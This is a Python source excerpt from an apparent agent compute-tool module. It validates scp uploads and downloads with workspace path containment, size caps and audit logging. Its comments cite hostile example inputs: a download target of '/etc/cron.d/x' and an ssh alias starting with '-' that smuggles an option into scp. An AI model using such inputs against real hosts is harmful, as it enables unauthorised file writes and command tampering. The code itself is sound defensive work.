            # all of it" for every reply between 64 KiB and 16 MiB.
            if proc.stdout_truncated or len(stdout) > _CALL_COMMAND_CAP:
                out["stdout_truncated"] = True
            if proc.stderr_truncated or len(stderr) > _CALL_COMMAND_CAP:
                out["stderr_truncated"] = True
            if out.get("stdout_truncated") or out.get("stderr_truncated"):
                out["hint"] = (
                    f"this alias produced more output than call_command keeps "
                    f"({_CALL_COMMAND_CAP} bytes; anything past "
                    f"{_REMOTE_STDOUT_CAP} was not even read). Redirect it to a "
                    f"file on the host and harvest that instead"
                )
            return out
        raise ComputeError(
            "call_command on a byoc provider requires a live sandbox; "
            "submit a job instead",
            "invalid_request",
        )

    def scp(self, kw: dict) -> dict:
        """Direct file transfer over an ssh alias.

        A compatibility surface, deliberately kept but no longer looser than the
        job path it sits beside: paths are checked, size is capped, and every
        call is audited. Previously it forwarded an agent-supplied string
        straight to `scp`.
        """
        # Both halves of `_split`, not just the family. Re-deriving the alias
        # with `provider.split(":", 1)[1]` discarded the `_safe_alias` that
        # `_split` had just applied to the very same string, so this surface
        # was looser than every other one in the module -- an alias beginning
        # with `-` reached `scp` as an option here and nowhere else.
        fam, alias = self._split(kw["provider"])
        if fam != "ssh":
            raise ComputeError("download/upload is ssh-only", "invalid_request")
        # The alias arrives with the call, so it is authorised here rather than
        # trusted the way a job record's is.
        alias = self._named_destination(alias)
        remote = _safe_remote_path(kw.get("remote"), label="remote path")

        if kw["direction"] == "down":
            local = self._safe_local_path(
                kw.get("local") or Path(remote).name, label="local path"
            )
            self._audit("compute_scp_download", alias=alias, remote=remote)
            self._run_scp(
                self._scp_argv(alias, remote=remote, local=str(local), upload=False),
                f"download {remote!r} from {alias}",
            )
            self._enforce_transfer_cap(local)
            return {"local": str(local)}

        local = self._safe_local_path(kw["local"], label="local path", must_exist=True)
        self._enforce_transfer_cap(local)
        self._audit("compute_scp_upload", alias=alias, remote=remote)
        self._run_scp(
            self._scp_argv(alias, remote=remote, local=str(local), upload=True),
            f"upload to {remote!r} on {alias}",
        )
        return {"remote": remote}

    def _safe_local_path(
        self, value: Any, *, label: str, must_exist: bool = False
    ) -> Path:
        """Resolve a local path and require it to stay inside the workspace.

        Without this, `direction="down"` with `local="/etc/cron.d/x"` writes
        wherever the daemon can write — the agent choosing the destination is
        the whole risk. Symlinks are resolved BEFORE the containment check, so a
        link planted inside the workspace cannot redirect the write outside it.
        """
        text = str(value or "").strip()
        if not text:
            raise ComputeError(f"{label} must not be empty", "invalid_request")
        if "\x00" in text:
            raise ComputeError(
                f"{label} must not contain a NUL byte", "invalid_request"
            )
        base = Path(self._workspace or Path.cwd()).resolve()
        candidate = Path(text)
        resolved = base / candidate if not candidate.is_absolute() else candidate
        resolved = resolved.resolve()
        if resolved != base and base not in resolved.parents:
            raise ComputeError(
                f"{label} must stay inside the workspace ({resolved} is outside "
                f"{base})",
                "invalid_request",
            )
        if must_exist and not resolved.is_file():
            raise ComputeError(f"{label} {text!r} is not a file", "invalid_request")
        return resolved

    @staticmethod
    def _enforce_transfer_cap(path: Path) -> None:
        try:
            size = path.stat().st_size
        except OSError:
            return
        if size > MAX_TRANSFER_BYTES:
            raise ComputeError(
                f"transfer of {size} bytes exceeds the {MAX_TRANSFER_BYTES} byte "
                f"cap for the direct scp surface; stage it through a job instead",
                "invalid_request",
            )

    def _audit(self, event: str, **fields: Any) -> None:
        """Record a direct-surface call. Redaction is the emitter's job."""
        try:
            from openai4s.observability import log_event

            log_event(event, **fields)
        except Exception:  # noqa: BLE001 - auditing must not fail the operation
            pass

    @staticmethod
    def _run_scp(argv: list[str], what: str) -> None:
        """Run one scp, raising on failure.

        Returning a path the transfer never produced is what made a failed copy
        look like a delivered file to the caller.
        """
        try:
            proc = _run_capped(argv, timeout=300)
        except subprocess.TimeoutExpired:
            raise ComputeError(f"{what} timed out after 300s", "transient")
        except OSError as e:
            raise ComputeError(f"{what} could not start: {e}", "transient")
        if proc.returncode != 0:
            raise ComputeError(
                f"{what} failed (scp exited {proc.returncode}): "
                f"{proc.stderr.decode('utf-8', 'replace').strip() or 'no stderr'}",
                "transient",
            )
